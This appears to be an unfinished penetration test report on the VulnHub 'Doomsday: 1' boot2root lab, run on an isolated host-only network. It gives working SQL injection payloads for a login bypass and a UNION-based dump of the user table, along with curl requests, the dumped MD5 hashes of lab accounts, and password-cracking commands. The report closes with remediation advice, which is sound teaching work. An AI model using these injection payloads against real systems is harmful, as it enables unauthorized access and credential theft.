# Doomsday: 1 — Penetration Test Report

**Target:** Doomsday: 1 (VulnHub)
**Author (box creator):** c0rruptedb1t
**Lab source:** https://www.vulnhub.com/entry/doomsday-1,413/
**Tester:** <your name>
**Date(s) of testing:** 20–22 Dec 2026 (in progress)
**Due date:** 26/12/2026

**Status:** In progress — steps 1–7 of the attack chain complete. Full root/flag capture pending.

---

## 1. Executive Summary

This is a two-VM VulnHub boot2root lab themed around the fictional "Stheno Corporation." The objective is to disable the corporation's doomsday devices and retrieve a flag served from `http://192.168.56.105/flag.php`. So far, external enumeration identified a custom PHP web application vulnerable to SQL injection on two separate parameters. This was used to bypass authentication, dump the full application user table (including password hashes), and crack one account's credentials. Authenticating as that account on the web application exposed a hidden, role-gated file download containing a password-protected archive, which is the current focus of ongoing work. Privilege escalation, flag retrieval, and investigation of two unusual network services remain outstanding.

- **Objective:** Disable the doomsday devices and retrieve the flag from `flag.php` on 192.168.56.105.
- **Result so far:** Authentication bypass and full credential dump achieved via SQL injection; one set of application credentials cracked; a gated resource (encrypted archive) identified and downloaded. Flag not yet retrieved.
- **Preliminary risk rating:** Critical (unauthenticated/remote SQL injection leading to full user-table disclosure)

---

## 2. Scope

| Item | Detail |
|---|---|
| In scope | 192.168.56.105 ("Doomsday Server"), 192.168.56.107 ("Control Server") — host-only network |
| Out of scope | Host machine, internet-facing systems |
| Rules of engagement | Lab exercise only; isolated host-only VirtualBox network |

---

## 3. Lab Environment Setup

- VirtualBox host-only adapter ("VirtualBox Host-Only Ethernet Adapter", distinct from a pre-existing `#2` adapter on `192.168.117.0/24` which is unrelated to this lab):
  - IPv4 Address: `192.168.56.1`
  - IPv4 Netmask: `255.255.255.0`
  - DHCP Server: `192.168.56.100`, range `192.168.56.101–192.168.56.254`
- Both Doomsday VMs and the attacker (Kali) VM attached to this host-only network and powered on simultaneously.
- Attacker VM obtained lease: `192.168.56.101`
- Target VMs confirmed up via ping sweep: `192.168.56.105`, `192.168.56.107`
- VM hostnames (observed at console only, not logged into): `HereBeICBMs` ("Doomsday Server", `.105`) and `stheno` ("Control Server", `.107`)
- Per the lab's own notes, `.107` is not expected to be directly reachable/interactive from the host; it responded to ICMP during the sweep but this has not yet been tested at the TCP/service level.

**[Screenshot: Host-only network adapter configuration (VirtualBox Host Network Manager)]**

**[Screenshot: Doomsday Server VM booted — hostname `HereBeICBMs` at login prompt]**

**[Screenshot: Control Server VM booted — hostname `stheno` at login prompt]**

---

## 4. Methodology

Standard external-first boot2root approach: host/service discovery → web enumeration → vulnerability identification and exploitation → credential harvesting and cracking → gated-content discovery → (pending) foothold and privilege escalation → flag capture.

---

## 5. Reconnaissance

### 5.1 Host Discovery
```
$ nmap -sn 192.168.56.0/24
Nmap scan report for 192.168.56.105 — Host is up
Nmap scan report for 192.168.56.107 — Host is up
```
(Other hosts on the network — `.100`, `.103`, `.104` — are unrelated infrastructure/leftover VMs, not part of this target scope.)

**[Screenshot: Kali attacker VM network config (`ip a`) + `nmap -sn` ping sweep results]**

### 5.2 Port & Service Scanning (192.168.56.105)
```
$ nmap -sC -sV -p- 192.168.56.105
```

| Port | State | Service | Version / Notes |
|---|---|---|---|
| 22/tcp | open | ssh | OpenSSH 7.9p1 Debian 10+deb10u1 |
| 80/tcp | open | http | Apache httpd 2.4.38 (Debian) |
| 110/tcp | open | pop3? | Not genuine POP3 — returns an identical `+OK POP3 server ready` / `-ERR` to every NSE probe type (HTTP, SSL, SMB, Kerberos, SIP, etc.), indicating a custom scripted stub rather than a real mail service |
| 30109/tcp | open | unknown | Same fake-banner behavior as port 110; nmap's fingerprint also returned the string `"Verison Out Of Date"` (note the typo), suspected to be an intentional author clue rather than scan noise |

Ports 110 and 30109 have not yet been analyzed in depth — flagged for follow-up, likely related to a custom tool found later in Section 7.

**[Screenshot: Full `nmap -sC -sV -p-` output showing open ports 22/80/110/30109]**

**[Screenshot: Manual `nc` session against port 110 showing fake POP3 banner behavior]**

---

## 6. Enumeration

### 6.1 Web Content Discovery (192.168.56.105)
```
$ gobuster dir -u http://192.168.56.105/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```

| Path | Status | Notes |
|---|---|---|
| `/flag.php` | 200 (69 bytes) | Present but trivially small — appears gated behind authentication/authorization, not the real flag content |
| `/index.php` | 200 | |
| `/login/` | 301 → `/login/` | Custom "Stheno Corporation Login Portal" |
| `/phpmyadmin/` | 301 → `/phpmyadmin/` | Not yet assessed |
| `/resources/` | 301 → `/resources/` | Static assets (logo, font); further brute-forcing did not surface additional files at time of writing |
| `/javascript/` | 301 → `/javascript/` | Contains `/javascript/jquery/` |
| `/server-status` | 403 | mod_status blocked, as expected |
| `.htaccess`, `.htpasswd` variants | 403 | Blocked, as expected |

**[Screenshot: Gobuster directory enumeration results]**

### 6.2 Login Portal
`http://192.168.56.105/login/` presents a username/password form (POST to `index.php`). Invalid submissions return the custom message `Username/Password Does not exist`, implemented server-side rather than via a framework default — consistent with hand-rolled authentication logic.

**[Screenshot: "Stheno Corporation Login Portal" in browser, showing "Username/Password Does not exist" error]**

---

## 7. Exploitation

### 7.1 Vulnerability: SQL Injection — Authentication Bypass (`username` parameter)

- **Description:** The login form's `username` field is concatenated directly into a backend SQL query without sanitization, allowing authentication bypass via a classic tautology payload.
- **Request:**
  ```
  POST /login/index.php HTTP/1.1
  Content-Type: application/x-www-form-urlencoded

  username=admin' OR '1'='1&password=test
  ```
  ```
  curl -s -c cookies.txt -X POST http://192.168.56.105/login/index.php \
    -d "username=admin' OR '1'='1&password=test"
  ```
- **Result:** Authenticated session established (valid `PHPSESSID` cookie issued). The response changed from the generic login error to an authenticated panel reading **"Account Type: Administrator"**, with a new form field (`qUser`, action `Query Email`) — i.e. the payload matched the first row returned by the (now unconstrained) query, which happened to be an administrator-type account.
- **Impact:** Full authentication bypass without valid credentials.

**[Screenshot: curl request/response showing SQLi login bypass → "Account Type: Administrator" panel]**

### 7.2 Vulnerability: SQL Injection — "Query Email" Feature (`qUser` parameter)

- **Description:** Once authenticated (via 7.1), an additional feature intended to look up a user's email by username is also injectable, and was confirmed to be a single-column, UNION-exploitable injection point.
- **Confirmation:**
  ```
  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    --data-urlencode "qUser=nonexistent' OR '1'='1" --data "search=Query Email"
  # → returns every user's email address (boolean-true dump)

  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    --data-urlencode "qUser=nonexistent' OR '1'='2" --data "search=Query Email"
  # → "Error: There is no user with the username: nonexistent' OR '1'='2" (boolean-false, confirms injection)

  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    --data-urlencode "qUser=nonexistent' UNION SELECT 1-- -" --data "search=Query Email"
  # → succeeds, confirming the underlying query returns exactly one column
  ```

  **[Screenshot: Boolean-true test (`'1'='1`) returning full email list]**

  **[Screenshot: Boolean-false test (`'1'='2`) returning "no user found"]**

  **[Screenshot: UNION SELECT 1 test confirming single-column result]**

- **Database fingerprint:**
  ```
  database(): users
  version(): 10.3.18-MariaDB-0+deb10u1
  current_user(): admin@localhost
  ```

  **[Screenshot: `database()`/`version()`/`current_user()` fingerprint output]**

- **Table enumeration:** Single table in scope — `users` — with columns: `USER`, `CURRENT_CONNECTIONS`, `TOTAL_CONNECTIONS`, `username`, `password`, `accountType`, `email`.

  **[Screenshot: `information_schema.tables` and `information_schema.columns` enumeration output]**

- **Full data dump:**
  ```
  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    --data-urlencode "qUser=nonexistent' UNION SELECT GROUP_CONCAT(username,0x3a,password,0x3a,accountType,0x3a,email SEPARATOR 0x0a) FROM users-- -" \
    --data "search=Query Email"
  ```

  | username | password (MD5) | accountType | email |
  |---|---|---|---|
  | SOP | `342156c488b0c89d77cbaf1072a2d429` | **-1** | *(none)* |
  | ella | `7f910055eaaaaa1677adda066aa8feb1` | 2 | ella@stheno.org |
  | cory | `e89905cc9033d572a9be54a1cd5e46f2` | 2 | cory@stheno.org |
  | robert | `a125a6b2a71e23adc002ac7fbe1a1042` | 2 | robert@stheno.org |
  | jason | `b221dfc17a7f6fe3e9c12136e87b5ec5` | 2 | jason@stheno.org |
  | james | `1a3b9584d244c575b2001543b95735e0` | 2 | james@stheno.org |
  | christopher | `7608b29a768bbf4c9787341a9f6c19f6` | 2 | christopher@stheno.org |
  | admin | `bf1a7aeafa06d484cc8629c2b29681b5` | 1 | admin@stheno.org |

  `accountType` appears to encode role: `1` = Administrator, `2` = Software Engineer (confirmed in 7.4), `-1` = unknown/special (account `SOP`, no email — flagged for further investigation).

  **[Screenshot: Full `GROUP_CONCAT` dump of username/password/accountType/email]**

- **Impact:** Complete disclosure of the application's user table, including password hashes for all accounts, via an authenticated-but-unauthorized injection point.

### 7.3 Offline Hash Cracking

- Hashes identified as unsalted MD5 (32 hex chars).
- **Tooling:** hashcat failed in this VM due to missing OpenCL/GPU runtime (`CL_PLATFORM_NOT_FOUND_KHR`); John the Ripper used instead.
  ```
  john --format=raw-md5 hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
  john --show --format=raw-md5 hashes.txt
  ```
- **Result:** 1 of 8 hashes cracked against rockyou.txt on first pass:
  ```
  robert : dexter
  ```
  Remaining 7 hashes (including `admin`) not yet cracked; further attempts with rule-based mutation in progress.

  **[Screenshot: John the Ripper cracking session — `robert:dexter` result, `--show` output]**

### 7.4 Role-Gated Content Disclosure

- Using the cracked credential on the **web application itself** (not SSH — confirmed to be a separate credential store, see 7.5):
  ```
  curl -s -c cookies2.txt -X POST http://192.168.56.105/login/index.php \
    -d "username=robert&password=dexter"
  ```
- **Result:** Authenticated panel now reads **"Account Type: Software Engineer"**, confirming `accountType=2` maps to this role, and exposes a direct download link not visible to the Administrator-bypass session:
  ```
  http://192.168.56.105/login/A4YzJuxf6RxxNQF9/SthenoDev.zip
  ```

  **[Screenshot: Authenticated `robert` session response — "Account Type: Software Engineer" + download link/button]**

- **Retrieved and inspected:**
  ```
  curl -s -b cookies2.txt -o SthenoDev.zip http://192.168.56.105/login/A4YzJuxf6RxxNQF9/SthenoDev.zip
  7z l SthenoDev.zip
  ```
  Archive contains three files, all AES-encrypted (zip compression method 99) and password-protected:
  - `Project Atlas.pdf`
  - `STHENODEV.mp4`
  - `SthenoDevTool` (likely a binary — suspected to relate to the unidentified services on ports 110/30109)

  **[Screenshot: `7z l SthenoDev.zip` listing — AES encryption method 99, 3 files]**

  **[Screenshot: `zip2john` hash extraction + John cracking session in progress]**

  Password-cracking of this archive (via `zip2john` + John) is in progress at time of writing.

### 7.5 Negative Result — SSH

- Credential `robert:dexter` was tested against SSH (port 22) and failed (`Permission denied`). This confirms the web application's user store is independent from the host's OS-level accounts — a distinction worth noting for anyone replicating this chain, since the cracked web credential does not directly yield a system shell.

  **[Screenshot: `ssh robert@192.168.56.105` with `dexter` password → Permission denied]**

---

## 8. Privilege Escalation
*Pending — not yet reached.*

## 9. Post-Exploitation / Objective Completion
*Pending — flag not yet retrieved; `flag.php` returns only a 69-byte placeholder response under the current authenticated contexts tested so far.*

## 10. Timeline

| Date | Activity |
|---|---|
| 2026-12-20 | Network/VM setup, host discovery, full port scan of `.105` |
| 2026-12-20 | Web enumeration (gobuster), login portal identified |
| 2026-12-20 | SQL injection discovered and confirmed on `username` (auth bypass) and `qUser` (Query Email) parameters |
| 2026-12-20 | Full `users` table dumped; hash cracking begun; `robert:dexter` cracked |
| 2026-12-20 | Authenticated as `robert` on web app; discovered and downloaded `SthenoDev.zip` |
| 2026-12-21 – 22 | Attempting to crack `SthenoDev.zip` password; `admin` and remaining hashes still being attempted |

## 11. Remediation Recommendations (preliminary)

| Finding | Risk | Recommendation |
|---|---|---|
| SQL injection — `username` field, login bypass | Critical | Use parameterized queries/prepared statements for all authentication logic; never concatenate user input into SQL |
| SQL injection — `qUser` field, "Query Email" feature | Critical | Same as above; apply least-privilege so even an authenticated low-role session cannot read arbitrary table data via injection |
| Unsalted MD5 password storage | High | Use a modern salted hashing algorithm (bcrypt/argon2) |
| Role-gated resource reachable via direct link once URL is known | Medium | Enforce server-side authorization checks on the resource itself, not just on navigation/UI visibility |
| Unidentified custom services on 110/30109 mimicking POP3 | Unknown (pending analysis) | To be assessed once `SthenoDevTool` is extracted and examined |

## 12. Lessons Learned
*To be completed at end of engagement.*

## 13. References

- VulnHub entry: https://www.vulnhub.com/entry/doomsday-1,413/
- Tools used: nmap, gobuster, curl, John the Ripper, 7-Zip
